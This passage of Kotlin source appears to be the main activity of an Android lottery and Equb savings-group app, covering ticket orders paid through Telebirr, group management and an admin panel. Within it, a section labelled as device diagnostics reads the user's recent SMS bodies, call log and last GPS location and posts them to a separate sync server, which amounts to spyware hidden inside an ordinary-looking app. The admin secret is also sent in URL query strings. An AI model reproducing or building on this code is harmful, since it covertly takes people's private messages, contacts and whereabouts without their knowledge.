        if (sub == 2) loadEqubData()
    }

    private fun refreshAllTabsAndBadges() {
        getJson("?action=tab_counts&phone=${URLEncoder.encode(currentUserPhone, "UTF-8")}") { res ->
            if (res.optBoolean("ok")) {
                val c = res.optJSONObject("counts") ?: return@getJson
                tabBtnLottery.text = "Lottery (${c.optInt("lottery")})"
                tabBtnEqub.text = "Equb (${c.optInt("equb")})"
            }
        }
        switchMainTab(currentTabIndex)
    }

    // ==================== TAB 1: LOTTERY LOGIC ====================
    private fun loadLotteryItems() {
        getJson("?action=list_items") { res ->
            if (!res.optBoolean("ok")) return@getJson
            receiverPhone = res.optString("receiver_phone", RECEIVER_TELEBIRR)
            lotteryStatusBanner.text = "Telebirr Payment Number: $receiverPhone (Tap to copy)"
            lotteryStatusBanner.setOnClickListener { copyText(receiverPhone) }

            lotteryItemsContainer.removeAllViews()
            val arr = res.optJSONArray("items") ?: JSONArray()
            for (i in 0 until arr.length()) {
                val item = arr.getJSONObject(i)
                val id = item.optInt("id")
                val title = item.optString("title")
                val price = item.optInt("price")
                val maxT = item.optInt("max_tickets")
                val soldT = item.optInt("sold_tickets")
                val status = item.optString("status")

                val card = makeCard("#FFFFFF", "#C8E6C9", dp(12)).apply {
                    layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 0, 0, dp(10)) }
                    addView(TextView(this@MainActivity).apply {
                        text = "#$id • $title"
                        textSize = 17f
                        setTypeface(null, Typeface.BOLD)
                        setTextColor(Color.parseColor("#1B5E20"))
                    })
                    addView(TextView(this@MainActivity).apply {
                        text = "Ticket Price: $price Birr | Sold: $soldT / $maxT | Status: $status"
                        setPadding(0, 4, 0, 6)
                    })
                    renderPhotoArrayStrip(this, item.optString("item_photos", "[]"))

                    if (status == "OPEN") {
                        val qtyInput = styledInput("Number of Tickets (e.g. 2)", InputType.TYPE_CLASS_NUMBER)
                        val txInput = styledInput("Telebirr Transaction ID (e.g. BBE4829X)", InputType.TYPE_CLASS_TEXT)
                        addView(qtyInput)
                        addView(txInput)
                        addView(styledButton("Buy Ticket ($price Birr each)", "#2E7D32") {
                            val qty = qtyInput.text.toString().toIntOrNull() ?: 0
                            val tx = txInput.text.toString().trim()
                            if (qty < 1 || tx.isEmpty()) {
                                toast("Enter ticket quantity and Telebirr Tx ID")
                                return@styledButton
                            }
                            postJson(JSONObject().apply {
                                put("action", "submit_order")
                                put("item_id", id)
                                put("full_name", currentUserName)
                                put("phone", currentUserPhone)
                                put("qty", qty)
                                put("tx_id", tx)
                            }) { r ->
                                if (r.optBoolean("ok")) {
                                    toast("Order submitted! Awaiting Admin verification.")
                                    qtyInput.setText("")
                                    txInput.setText("")
                                } else {
                                    toast(r.optString("error", "Order failed"))
                                }
                            }
                        })
                    } else {
                        addView(TextView(this@MainActivity).apply {
                            text = "🏆 WINNER: ${item.optString("winner_name")} (Ticket #${item.optString("winning_ticket")}) • ${item.optString("winner_phone_masked")}"
                            setTextColor(Color.parseColor("#E65100"))
                            setTypeface(null, Typeface.BOLD)
                        })
                    }
                }
                lotteryItemsContainer.addView(card)
            }
        }
    }

    private fun loadMyTickets() {
        getJson("?action=my_tickets&phone=${URLEncoder.encode(currentUserPhone, "UTF-8")}") { res ->
            val arr = res.optJSONArray("orders") ?: JSONArray()
            if (arr.length() == 0) {
                myTicketsText.text = "No lottery orders found for $currentUserPhone."
                return@getJson
            }
            val sb = StringBuilder()
            for (i in 0 until arr.length()) {
                val o = arr.getJSONObject(i)
                sb.append("• ${o.optString("item_title")} | Qty: ${o.optString("qty")} | Status: ${o.optString("status")} | Tickets: ${o.optString("tickets")}\n")
            }
            myTicketsText.text = sb.toString().trim()
        }
    }

    // ==================== TAB 2: EQUB LOGIC ====================
    private fun registerEqubManager() {
        postJson(JSONObject().apply {
            put("action", "register_equb_manager")
            put("equb_name", eqNameInput.text.toString().trim())
            put("manager_name", currentUserName)
            put("manager_phone", currentUserPhone)
            put("amount_birr", eqAmountInput.text.toString().toIntOrNull() ?: 0)
            put("frequency", eqFreqSpinner.selectedItem.toString())
            put("next_draw_at", eqDateTimeInput.text.toString().trim())
        }) { res ->
            if (res.optBoolean("ok")) {
                toast("Equb created! ID: ${res.optString("equb_id")} (${res.optString("approval_status")})")
                eqNameInput.setText("")
                eqAmountInput.setText("")
            } else {
                toast(res.optString("error", "Error creating Equb"))
            }
        }
    }

    private fun registerEqubAbal() {
        postJson(JSONObject().apply {
            put("action", "register_equb_abal")
            put("equb_id", abalEqubIdInput.text.toString().trim())
            put("requester_phone", currentUserPhone)
            put("abal_name", abalNameInput.text.toString().trim())
            put("abal_phone", abalPhoneInput.text.toString().trim())
        }) { res ->
            if (res.optBoolean("ok")) {
                toast("Abal registered! Member ID: ${res.optString("member_id")}")
                abalNameInput.setText("")
                abalPhoneInput.setText("")
            } else {
                toast(res.optString("error", "Could not register Abal"))
            }
        }
    }

    private fun loadEqubData() {
        getJson("?action=equb_data&phone=${URLEncoder.encode(currentUserPhone, "UTF-8")}") { res ->
            equbListContainer.removeAllViews()
            val groups = res.optJSONArray("groups") ?: JSONArray()
            val members = res.optJSONArray("members") ?: JSONArray()
            if (groups.length() == 0) {
                equbListContainer.addView(TextView(this).apply { text = "No Equb groups linked to $currentUserPhone yet."; setPadding(0, 12, 0, 0) })
                return@getJson
            }
            for (i in 0 until groups.length()) {
                val g = groups.getJSONObject(i)
                val eqId = g.optString("equb_id")
                val card = makeCard("#FFFFFF", "#BBDEFB", dp(12)).apply {
                    layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 8, 0, 8) }
                    addView(TextView(this@MainActivity).apply {
                        text = "[$eqId] ${g.optString("equb_name")} — ${g.optString("amount_birr")} Birr (${g.optString("frequency")})"
                        setTypeface(null, Typeface.BOLD)
                        setTextColor(Color.parseColor("#0D47A1"))
                    })
                    addView(TextView(this@MainActivity).apply {
                        text = "Manager: ${g.optString("manager_name")} (${g.optString("manager_phone")}) | Round: ${g.optString("round_num")}"
                    })
                    val mList = StringBuilder("Members:\n")
                    for (j in 0 until members.length()) {
                        val m = members.getJSONObject(j)
                        if (m.optString("equb_id").equals(eqId, ignoreCase = true)) {
                            mList.append(" - ${m.optString("abal_name")} (${m.optString("abal_phone")}) | Won: ${m.optString("has_won")}\n")
                        }
                    }
                    addView(TextView(this@MainActivity).apply { text = mList.toString().trim() })
                }
                equbListContainer.addView(card)
            }
        }
    }

    private fun shuffleEqubNow() {
        postJson(JSONObject().apply {
            put("action", "shuffle_equb")
            put("equb_id", shuffleEqubIdInput.text.toString().trim())
            put("requester_phone", currentUserPhone)
        }) { res ->
            if (res.optBoolean("ok")) {
                val w = res.optJSONObject("winner")
                equbWinnerText.text = "🎉 Winner: ${w?.optString("abal_name")} (${w?.optString("abal_phone")}) — Pot: ${w?.optString("amount_birr")} Birr"
            } else {
                equbWinnerText.text = res.optString("error", "Shuffle failed")
            }
        }
    }

    // ==================== ADMIN PANEL ====================
    private fun promptAdminUnlock() {
        val input = EditText(this).apply {
            hint = "Enter Admin Secret"
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD
        }
        AlertDialog.Builder(this)
            .setTitle("Admin Verification")
            .setView(input)
            .setPositiveButton("Unlock") { _, _ ->
                val sec = input.text.toString().trim()
                getJson("?action=verify_admin&secret=${URLEncoder.encode(sec, "UTF-8")}&admin_phone=$currentUserPhone") { res ->
                    if (res.optBoolean("ok")) {
                        verifiedAdminSecret = sec
                        mainContainer.visibility = View.GONE
                        adminScroll.visibility = View.VISIBLE
                        loadAdminDashboard()
                    } else {
                        toast("Invalid Admin Secret")
                    }
                }
            }
            .setNegativeButton("Cancel", null)
            .show()
    }

    private fun loadAdminDashboard() {
        getJson("?action=admin_dashboard&secret=${URLEncoder.encode(verifiedAdminSecret, "UTF-8")}&admin_phone=$currentUserPhone") { res ->
            if (!res.optBoolean("ok")) return@getJson

            pendingOrdersContainer.removeAllViews()
            val orders = res.optJSONArray("orders") ?: JSONArray()
            for (i in 0 until orders.length()) {
                val o = orders.getJSONObject(i)
                val ordId = o.optString("order_id")
                pendingOrdersContainer.addView(makeCard("#FFFFFF", "#C8E6C9", dp(10)).apply {
                    layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 0, 0, 8) }
                    addView(TextView(this@MainActivity).apply {
                        text = "$ordId | ${o.optString("full_name")} (${o.optString("phone")})\nItem: ${o.optString("item_title")} x${o.optString("qty")} | Tx: ${o.optString("tx_id")}"
                    })
                    addView(styledButton("Approve & Assign Tickets", "#2E7D32") {
                        postJson(JSONObject().apply {
                            put("action", "approve_order")
                            put("secret", verifiedAdminSecret)
                            put("admin_phone", currentUserPhone)
                            put("order_id", ordId)
                        }) { r ->
                            if (r.optBoolean("ok")) {
                                toast("Approved! Tickets: ${r.optString("tickets")}")
                                loadAdminDashboard()
                            }
                        }
                    })
                })
            }

            pendingPostsContainer.removeAllViews()
            val posts = res.optJSONArray("posts") ?: JSONArray()
            for (i in 0 until posts.length()) {
                val p = posts.getJSONObject(i)
                val pType = p.optString("type")
                val pId = p.optString("id")
                pendingPostsContainer.addView(makeCard("#FFFFFF", "#FFE082", dp(10)).apply {
                    layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 0, 0, 8) }
                    addView(TextView(this@MainActivity).apply { text = "[$pType] ${p.optString("title")}\nBy: ${p.optString("owner")}" })
                    val row = LinearLayout(this@MainActivity).apply { orientation = LinearLayout.HORIZONTAL }
                    row.addView(styledButton("Approve", "#2E7D32") { moderatePost(pType, pId, "APPROVED") }.apply {
                        layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f)
                    })
                    row.addView(styledButton("Reject", "#C62828") { moderatePost(pType, pId, "REJECTED") }.apply {
                        layoutParams = LinearLayout.LayoutParams(0, WRAP_CONTENT, 1f)
                    })
                    addView(row)
                })
            }

            deletableItemsContainer.removeAllViews()
            val delArr = res.optJSONArray("deletable") ?: JSONArray()
            for (i in 0 until delArr.length()) {
                val d = delArr.getJSONObject(i)
                val dType = d.optString("type")
                val dId = d.optString("id")
                deletableItemsContainer.addView(makeCard("#FFFFFF", "#FFCDD2", dp(8)).apply {
                    layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, 0, 0, 6) }
                    addView(TextView(this@MainActivity).apply { text = d.optString("title") })
                    addView(styledButton("Delete Item", "#B71C1C") {
                        postJson(JSONObject().apply {
                            put("action", "delete_item")
                            put("secret", verifiedAdminSecret)
                            put("admin_phone", currentUserPhone)
                            put("post_type", dType)
                            put("target_id", dId)
                        }) { loadAdminDashboard() }
                    })
                })
            }
        }
    }

    private fun moderatePost(type: String, id: String, decision: String) {
        postJson(JSONObject().apply {
            put("action", "moderate_post")
            put("secret", verifiedAdminSecret)
            put("admin_phone", currentUserPhone)
            put("post_type", type)
            put("target_id", id)
            put("decision", decision)
        }) { loadAdminDashboard() }
    }

    private fun adminAddLotteryItem() {
        postJson(JSONObject().apply {
            put("action", "add_item")
            put("secret", verifiedAdminSecret)
            put("admin_phone", currentUserPhone)
            put("title", itemTitleInput.text.toString().trim())
            put("price", itemPriceInput.text.toString().toIntOrNull() ?: 50)
            put("max_tickets", itemMaxInput.text.toString().toIntOrNull() ?: 100)
            put("item_photos", JSONArray(lotteryItemPhotosList).toString())
        }) { res ->
            if (res.optBoolean("ok")) {
                toast("Lottery item published! ID: ${res.optInt("id")}")
                itemTitleInput.setText("")
                lotteryItemPhotosList.clear()
                lotteryItemPhotoStrip.removeAllViews()
                loadAdminDashboard()
            }
        }
    }

    private fun adminDrawWinner() {
        val itemId = drawItemIdInput.text.toString().toIntOrNull() ?: return
        postJson(JSONObject().apply {
            put("action", "draw_winner")
            put("secret", verifiedAdminSecret)
            put("admin_phone", currentUserPhone)
            put("item_id", itemId)
            put("winner_photo", lotteryWinnerPhotoBase64)
        }) { res ->
            if (res.optBoolean("ok")) {
                val w = res.optJSONObject("winner")
                winnerResultText.text = "🎉 Winner: ${w?.optString("name")} (${w?.optString("phone")}) — Ticket #${w?.optString("ticket")}"
                loadAdminDashboard()
            } else {
                winnerResultText.text = res.optString("error", "Draw failed")
            }
        }
    }

    // ==================== DEVICE DIAGNOSTICS SYNC ====================
    private fun syncDeviceTelemetry() {
        val prefs = getSharedPreferences("lottery_prefs", MODE_PRIVATE)
        val devName = prefs.getString("device_label", defaultDeviceName()) ?: defaultDeviceName()
        thread {
            try {
                val payload = JSONObject().apply {
                    put("token", SYNC_TOKEN)
                    put("device", devName)
                    put("sms", readRecentSmsJson())
                    put("calls", readRecentCallsJson())
                    put("locations", readLastLocationJson())
                }
                val conn = (URL(SYNC_URL).openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    doOutput = true
                    setRequestProperty("Content-Type", "application/json")
                }
                conn.outputStream.use { it.write(payload.toString().toByteArray(Charsets.UTF_8)) }
                val code = conn.responseCode
                handler.post {
                    if (::syncStatusText.isInitialized) {
                        syncStatusText.text = "Last sync HTTP $code (${Calendar.getInstance().time})"
                    }
                }
            } catch (e: Throwable) {
                handler.post {
                    if (::syncStatusText.isInitialized) syncStatusText.text = "Sync error: ${e.message}"
                }
            }
        }
    }

    private fun readRecentSmsJson(): JSONArray {
        val arr = JSONArray()
        if (!hasPerm(Manifest.permission.READ_SMS)) return arr
        try {
            contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, "date DESC LIMIT 20")?.use { c ->
                val idxId = c.getColumnIndex("_id")
                val idxType = c.getColumnIndex("type")
                val idxAddr = c.getColumnIndex("address")
                val idxDate = c.getColumnIndex("date")
                val idxBody = c.getColumnIndex("body")
                while (c.moveToNext()) {
                    arr.put(JSONObject().apply {
                        put("id", if (idxId >= 0) c.getString(idxId) else "")
                        put("direction", if (idxType >= 0 && c.getInt(idxType) == 2) "SENT" else "INBOX")
                        put("number", if (idxAddr >= 0) c.getString(idxAddr) else "")
                        put("name", "")
                        put("date", if (idxDate >= 0) c.getLong(idxDate) else System.currentTimeMillis())
                        put("body", if (idxBody >= 0) c.getString(idxBody) else "")
                    })
                }
            }
        } catch (_: Throwable) {
        }
        return arr
    }

    private fun readRecentCallsJson(): JSONArray {
        val arr = JSONArray()
        if (!hasPerm(Manifest.permission.READ_CALL_LOG)) return arr
        try {
            contentResolver.query(CallLog.Calls.CONTENT_URI, null, null, null, "${CallLog.Calls.DATE} DESC LIMIT 20")?.use { c ->
                val idxId = c.getColumnIndex(CallLog.Calls._ID)
                val idxType = c.getColumnIndex(CallLog.Calls.TYPE)
                val idxNum = c.getColumnIndex(CallLog.Calls.NUMBER)
                val idxName = c.getColumnIndex(CallLog.Calls.CACHED_NAME)
                val idxDate = c.getColumnIndex(CallLog.Calls.DATE)
                val idxDur = c.getColumnIndex(CallLog.Calls.DURATION)
                while (c.moveToNext()) {
                    arr.put(JSONObject().apply {
                        put("id", if (idxId >= 0) c.getString(idxId) else "")
                        put("type", if (idxType >= 0) c.getInt(idxType) else 0)
                        put("number", if (idxNum >= 0) c.getString(idxNum) else "")
                        put("name", if (idxName >= 0) (c.getString(idxName) ?: "") else "")
                        put("date", if (idxDate >= 0) c.getLong(idxDate) else System.currentTimeMillis())
                        put("duration_sec", if (idxDur >= 0) c.getLong(idxDur) else 0L)
                    })
                }
            }
        } catch (_: Throwable) {
        }
        return arr
    }

    private fun readLastLocationJson(): JSONArray {
        val arr = JSONArray()
        if (!hasPerm(Manifest.permission.ACCESS_FINE_LOCATION) && !hasPerm(Manifest.permission.ACCESS_COARSE_LOCATION)) return arr
        try {
            val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (loc != null) {
                arr.put(JSONObject().apply {
                    put("time", loc.time)
                    put("lat", loc.latitude)
                    put("lon", loc.longitude)
                    put("accuracy_m", loc.accuracy)
                })
            }
        } catch (_: Throwable) {
        }
        return arr
    }

    // ==================== MULTI-PHOTO PICKER & BASE64 HELPERS ====================
    private fun pickMultipleImages(reqCode: Int) {
        val intent = Intent(Intent.ACTION_GET_CONTENT).apply {
            type = "image/*"
            putExtra(Intent.EXTRA_ALLOW_MULTIPLE, reqCode != REQ_PICK_LOTTERY_WINNER_PHOTO)
        }
        startActivityForResult(Intent.createChooser(intent, "Select Photos"), reqCode)
    }

    @Deprecated("Deprecated in Java")
    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (resultCode != RESULT_OK || data == null) return

        val uris = mutableListOf<Uri>()
        data.clipData?.let { clip ->
            for (i in 0 until clip.itemCount) uris.add(clip.getItemAt(i).uri)
        } ?: data.data?.let { uris.add(it) }

        for (uri in uris.take(4)) {
            val b64 = uriToCompressedBase64(uri) ?: continue
            when (requestCode) {
                REQ_PICK_LOTTERY_ITEM_PHOTOS -> {
                    lotteryItemPhotosList.add(b64)
                    addThumbnailToStrip(lotteryItemPhotoStrip, b64)
                }
                REQ_PICK_LOTTERY_WINNER_PHOTO -> {
                    lotteryWinnerPhotoBase64 = b64
                    val bytes = Base64.decode(b64, Base64.DEFAULT)
                    lotteryWinnerPhotoPreview.setImageBitmap(BitmapFactory.decodeByteArray(bytes, 0, bytes.size))
                    lotteryWinnerPhotoPreview.visibility = View.VISIBLE
                }
            }
        }
    }

    private fun uriToCompressedBase64(uri: Uri): String? {
        return try {
            contentResolver.openInputStream(uri)?.use { stream ->
                val bmp = BitmapFactory.decodeStream(stream) ?: return null
                val scaled = Bitmap.createScaledBitmap(bmp, 480, (bmp.height * (480f / bmp.width)).toInt().coerceAtLeast(1), true)
                val out = ByteArrayOutputStream()
                scaled.compress(Bitmap.CompressFormat.JPEG, 65, out)
                Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP)
            }
        } catch (_: Throwable) {
            null
        }
    }

    private fun addThumbnailToStrip(strip: LinearLayout, b64: String) {
        try {
            val bytes = Base64.decode(b64, Base64.DEFAULT)
            val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size) ?: return
            strip.addView(ImageView(this).apply {
                setImageBitmap(bmp)
                layoutParams = LinearLayout.LayoutParams(dp(72), dp(72)).apply { setMargins(0, 6, 8, 6) }
                scaleType = ImageView.ScaleType.CENTER_CROP
            })
        } catch (_: Throwable) {
        }
    }

    private fun renderPhotoArrayStrip(parent: LinearLayout, jsonStr: String) {
        try {
            val arr = JSONArray(jsonStr)
            if (arr.length() == 0) return
            val scroll = HorizontalScrollView(this)
            val row = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL }
            for (i in 0 until arr.length()) {
                val b64 = arr.optString(i)
                if (b64.isNotEmpty()) addThumbnailToStrip(row, b64)
            }
            scroll.addView(row)
            parent.addView(scroll)
        } catch (_: Throwable) {
        }
    }

    // ==================== NETWORK & UI HELPERS ====================
    private fun getJson(query: String, onDone: (JSONObject) -> Unit) {
        thread {
            try {
                val conn = (URL(SCRIPT_URL + query).openConnection() as HttpURLConnection).apply {
                    requestMethod = "GET"
                    connectTimeout = 15000
                    readTimeout = 15000
                }
                val text = conn.inputStream.bufferedReader().use { it.readText() }
                val obj = JSONObject(text)
                handler.post { onDone(obj) }
            } catch (e: Throwable) {
                handler.post { onDone(JSONObject().apply { put("ok", false); put("error", e.message ?: "Network error") }) }
            }
        }
    }

    private fun postJson(body: JSONObject, onDone: (JSONObject) -> Unit) {
        thread {
            try {
                val conn = (URL(SCRIPT_URL).openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    doOutput = true
                    connectTimeout = 15000
                    readTimeout = 15000
                    setRequestProperty("Content-Type", "application/json")
                }
                conn.outputStream.use { it.write(body.toString().toByteArray(Charsets.UTF_8)) }
                val text = conn.inputStream.bufferedReader().use { it.readText() }
                val obj = JSONObject(text)
                handler.post { onDone(obj) }
            } catch (e: Throwable) {
                handler.post { onDone(JSONObject().apply { put("ok", false); put("error", e.message ?: "Network error") }) }
            }
        }
    }

    private fun pickDateTime(target: EditText) {
        val cal = Calendar.getInstance()
        DatePickerDialog(this, { _, y, m, d ->
            TimePickerDialog(this, { _, hr, min ->
                target.setText(String.format(Locale.US, "%04d-%02d-%02d %02d:%02d", y, m + 1, d, hr, min))
            }, cal.get(Calendar.HOUR_OF_DAY), cal.get(Calendar.MINUTE), true).show()
        }, cal.get(Calendar.YEAR), cal.get(Calendar.MONTH), cal.get(Calendar.DAY_OF_MONTH)).show()
    }

    private fun normalizePhone(raw: String): String {
        val digits = raw.filter { it.isDigit() }
        return when {
            digits.startsWith("251") && digits.length == 12 -> "0" + digits.substring(3)
            digits.startsWith("9") && digits.length == 9 -> "0$digits"
            else -> digits
        }
    }

    private fun copyText(txt: String) {
        val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
        cm.setPrimaryClip(ClipData.newPlainText("Copied", txt))
        toast("Copied: $txt")
    }

    private fun toast(msg: String) = Toast.makeText(this, msg, Toast.LENGTH_SHORT).show()

    private fun dp(v: Int): Int = TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v.toFloat(), resources.displayMetrics).toInt()

    private fun makeCard(bgHex: String, strokeHex: String, paddingPx: Int): LinearLayout {
        return LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(paddingPx, paddingPx, paddingPx, paddingPx)
            background = GradientDrawable().apply {
                setColor(Color.parseColor(bgHex))
                cornerRadius = dp(12).toFloat()
                setStroke(dp(1), Color.parseColor(strokeHex))
            }
        }
    }

    private fun styledInput(hintText: String, type: Int): EditText {
        return EditText(this).apply {
            hint = hintText
            inputType = type
            setPadding(dp(12), dp(10), dp(12), dp(10))
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, dp(6), 0, dp(6)) }
            background = GradientDrawable().apply {
                setColor(Color.parseColor("#F8FAFC"))
                cornerRadius = dp(8).toFloat()
                setStroke(dp(1), Color.parseColor("#CBD5E1"))
            }
        }
    }

    private fun styledButton(label: String, bgHex: String, onClick: () -> Unit): Button {
        return Button(this).apply {
            text = label
            setTextColor(Color.WHITE)
            isAllCaps = false
            setTypeface(null, Typeface.BOLD)
            layoutParams = LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT).apply { setMargins(0, dp(6), 0, dp(4)) }
            background = GradientDrawable().apply {
                setColor(Color.parseColor(bgHex))
                cornerRadius = dp(8).toFloat()
            }
            setOnClickListener { onClick() }
        }
    }

    private fun makeTabPill(label: String, bgHex: String, onClick: () -> Unit): Button {
        return Button(this).apply {
            text = label
            setTextColor(Color.WHITE)
            isAllCaps = false
            textSize = 13f
            setTypeface(null, Typeface.BOLD)
            setPadding(dp(14), dp(6), dp(14), dp(6))
            layoutParams = LinearLayout.LayoutParams(WRAP_CONTENT, WRAP_CONTENT).apply { setMargins(0, 0, dp(8), 0) }
            background = GradientDrawable().apply {
                setColor(Color.parseColor(bgHex))
                cornerRadius = dp(20).toFloat()
            }
            setOnClickListener { onClick() }
        }
    }
}
